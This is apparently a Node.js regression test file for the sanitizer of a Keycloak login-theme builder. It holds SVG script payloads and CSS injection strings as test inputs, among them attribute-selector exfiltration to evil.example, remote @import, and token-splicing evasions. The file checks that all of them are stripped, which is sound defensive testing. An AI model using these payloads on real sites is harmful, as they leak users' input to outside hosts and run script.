// Regression tests for the first independent review round. Each one failed before its fix.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { sanitize, defaults, buildMessages, buildCss, themeFiles, jarFiles } from '../site/js/theme.js';

const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
const SVG = 'data:image/svg+xml;base64,' + Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>').toString('base64');

test('SVG is refused everywhere: served from the Keycloak origin it would run script', () => {
  const m = sanitize({ logo: { data: SVG, dark: SVG }, background: { type: 'image', image: SVG }, favicon: SVG });
  assert.equal(m.logo.data, null);
  assert.equal(m.logo.dark, null);
  assert.equal(m.background.image, null);
  assert.equal(m.favicon, null);
  assert.equal(sanitize({ logo: { data: PNG } }).logo.data, PNG);
});

test('custom CSS cannot reach other hosts: no url() except data images, no @import, no escapes to hide them', () => {
  const evil = [
    'input[value^=a]{background:url(//evil.example/a)}',
    '@import url("https://evil.example/x.css");',
    '@import "https://evil.example/x.css";',
    '@font-face{font-family:x;src:url(https://evil.example/f.woff)}',
    'a{background:u\\72l(https://evil.example/a)}',
    'a{background:image-set("https://evil.example/a.png" 1x)}',
    'a{background:URL( "http://evil.example/a" )}',
  ];
  for (const css of evil) {
    const out = sanitize({ customCss: css }).customCss;
    assert.doesNotMatch(out, /(url|image-set|src)\s*\([^)]*evil/i, css);
    assert.doesNotMatch(out, /@import/i, css);
  }
  const ok = 'h1{color:red;background:url("data:image/png;base64,AAAA")}';
  assert.equal(sanitize({ customCss: ok }).customCss, ok);
});

test('message texts survive MessageFormat: apostrophes doubled, braces quoted', () => {
  const props = buildMessages({ ...defaults(), texts: { fr: { usernameOrEmail: "Nom d'utilisateur {0}" } } }).fr;
  const line = props.split('\n').find((l) => l.startsWith('usernameOrEmail='));
  assert.equal(line, "usernameOrEmail=Nom d''utilisateur '{'0'}'");
});

test('theme names cannot shadow Keycloak built-in themes', () => {
  for (const n of ['keycloak', 'base', 'keycloak-v2', 'admin', 'account', 'email', 'common']) assert.equal(sanitize({ name: n }).name, defaults().name, n);
  assert.equal(sanitize({ name: 'acme-login' }).name, 'acme-login');
});

test('base64 whose length is not a multiple of four is refused, so a download cannot throw', () => {
  const bad = 'data:image/png;base64,AAAAA';
  assert.equal(sanitize({ logo: { data: bad } }).logo.data, null);
  assert.doesNotThrow(() => jarFiles({ ...defaults(), logo: { data: bad, dark: null, height: 56 } }));
  assert.doesNotThrow(() => themeFiles({ ...defaults(), favicon: 'data:image/png;base64,AAAAA' }));
  assert.doesNotThrow(() => buildCss({ logo: { data: bad } }));
});

test('custom CSS: an unterminated url( at the end still cannot reach another host', () => {
  for (const css of ['p{background:url(http://evil.example/HIT', '--x:url(http://evil.example/x', 'a{b:URL(//evil.example', 'a{background:url("data:image/png;base64,AAAA" url(http://evil.example/x']) {
    const out = sanitize({ customCss: css }).customCss;
    assert.doesNotMatch(out, /url\s*\((?!\s*["']?data:image\/(png|jpeg|webp|gif);base64,[A-Za-z0-9+/=]+["']?\s*\))/i, css);
  }
});

test('custom CSS: removing one token cannot splice another together', () => {
  assert.doesNotMatch(sanitize({ customCss: '</st@import x;yle><img src=x>' }).customCss, /<\/style|</i);
  assert.doesNotMatch(sanitize({ customCss: '@imp@import x;ort "http://evil.test/a.css";' }).customCss, /@import/i);
  assert.doesNotMatch(sanitize({ customCss: 'a{b:ur@import x;l(http://evil.test/a)}' }).customCss, /url\(http/i);
  assert.doesNotMatch(sanitize({ customCss: 'a{background:attr(x type(<url>))}' }).customCss, /attr\s*\(/i);
});

test('choice fields only take their own string values, never an array or object that coerces to one', () => {
  assert.equal(sanitize({ base: ['v2'] }).base, 'v2');
  const m = sanitize({ base: ['classic'], font: ['mono'], shadow: ['strong'], banner: { style: ['solid'] }, tooltip: { style: ['card'] } });
  assert.equal(m.base, defaults().base);
  assert.equal(m.font, defaults().font);
  assert.equal(m.shadow, defaults().shadow);
  assert.equal(m.banner.style, defaults().banner.style);
  assert.equal(m.tooltip.style, defaults().tooltip.style);
  for (const v of ['v2', 'classic']) assert.equal(sanitize({ base: v }).base, v);
});

test('custom CSS: the image() function (a bare-string URL, no url( needed) is removed', () => {
  for (const css of ['a{b:image("https://evil.example/x.png")}', 'a{b:-webkit-image("https://evil.example/x.png")}', 'a{b:IMAGE( \'//evil.example/x\' )}']) {
    assert.doesNotMatch(sanitize({ customCss: css }).customCss, /image\s*\(/i, css);
  }
  assert.match(sanitize({ customCss: 'a{b:image-set(x)}' }).customCss, /removed\(/);
});

test('custom CSS: a spliced placeholder cannot duplicate an allowed data url', () => {
  const out = sanitize({ customCss: '@@K@import x;TS0@@url("data:image/png;base64,AAAA")' }).customCss;
  assert.equal((out.match(/data:image/g) || []).length, 1);
  assert.doesNotMatch(out, /@@KTS/);
});
